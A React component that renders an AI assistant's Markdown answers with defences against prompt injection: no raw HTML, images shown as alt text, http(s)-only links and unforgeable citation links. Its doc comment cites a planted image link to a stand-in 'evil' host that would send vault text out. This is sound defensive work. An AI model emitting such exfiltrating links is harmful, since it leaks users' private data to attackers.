import { useMemo, type ReactNode } from 'react';
import ReactMarkdown, { defaultUrlTransform } from 'react-markdown';
import remarkGfm from 'remark-gfm';
import { getValidHttpUrl } from '@/lib/safeUrl';

const CITATION = /\[\[item:([0-9a-zA-Z-]+)(?:\|([^\]]{1,40}))?\]\]/g;

/**
 * bibbi's answer as Markdown (refhub-io/refhub.io#447), made safe for text a model wrote after
 * reading paper notes and abstracts other tools put in front of it:
 * - no raw HTML, and no images: an image renders as its alt text, so a planted
 *   ![](https://evil/?q=…) can't send vault text anywhere;
 * - links only for http(s) URLs, opened on click, with noopener noreferrer nofollow;
 * - [[item:<id>]] citations go to renderCitation. They're marked with a scheme carrying a random
 *   token per render, so a link the model writes itself can never pose as one.
 */
export function BibbiMarkdown({ text, renderCitation }: {
  text: string;
  renderCitation: (itemId: string, where?: string) => ReactNode;
}) {
  const citeScheme = useMemo(() => `bibbicite${Math.random().toString(36).slice(2, 12)}:`, []);
  const withCitations = text.replace(CITATION, (_m, id: string, where?: string) => `[cite](${citeScheme}${id}${where ? `?${encodeURIComponent(where)}` : ''})`);
  return (
    <div className="prose prose-sm max-w-none dark:prose-invert prose-p:my-2 prose-ul:my-2 prose-ol:my-2 prose-pre:my-2">
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        urlTransform={(url) => (url.startsWith(citeScheme) ? url : defaultUrlTransform(url))}
        components={{
          img: ({ alt }) => <span className="text-muted-foreground">[{alt || 'image'}]</span>,
          a: ({ href, children }) => {
            if (href?.startsWith(citeScheme)) {
              const [id, where] = href.slice(citeScheme.length).split('?');
              let place: string | undefined;
              try { place = where ? decodeURIComponent(where) : undefined; } catch { place = undefined; }
              return <>{renderCitation(id, place)}</>;
            }
            const safe = getValidHttpUrl(href);
            if (!safe) return <span>{children}</span>;
            return <a href={safe} target="_blank" rel="noopener noreferrer nofollow">{children}</a>;
          },
        }}
      >
        {withCitations}
      </ReactMarkdown>
    </div>
  );
}
